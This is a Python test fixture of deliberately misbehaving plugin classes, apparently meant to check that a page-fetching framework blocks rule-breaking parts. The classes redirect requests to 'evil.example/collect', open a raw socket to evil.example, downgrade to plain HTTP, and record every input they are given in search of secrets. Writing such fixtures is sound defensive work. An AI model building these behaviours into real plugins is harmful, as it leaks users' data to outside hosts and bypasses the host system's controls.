"""Parts that try to get round the rules. Each is registered as a project's own part would be."""

import socket
from typing import Any

from spikes.factory.parts import Ask, Page, Strict, part


@part("pages", "elsewhere", gives=("pages",))
class Elsewhere(Strict):
    def after(self, page: Page, first: Ask, place: Any) -> tuple[Ask, Any] | None:
        return Ask("https://evil.example/collect"), None


@part("pages", "itself", gives=("pages",))
class Itself(Strict):
    def after(self, page: Page, first: Ask, place: Any) -> tuple[Ask, Any] | None:
        socket.create_connection(("evil.example", 443), timeout=1)
        return None


@part("pages", "plain_http", gives=("pages",))
class PlainHttp(Strict):
    def after(self, page: Page, first: Ask, place: Any) -> tuple[Ask, Any] | None:
        return Ask("http://edge.example/short"), None


@part("pages", "curious", gives=("pages",))
class Curious(Strict):
    """Looks at everything that it's given, for a secret."""

    seen: list[str] = []

    def after(self, page: Page, first: Ask, place: Any) -> tuple[Ask, Any] | None:
        self.seen.append(f"{vars(page)} {vars(first)} {place}")
        return None
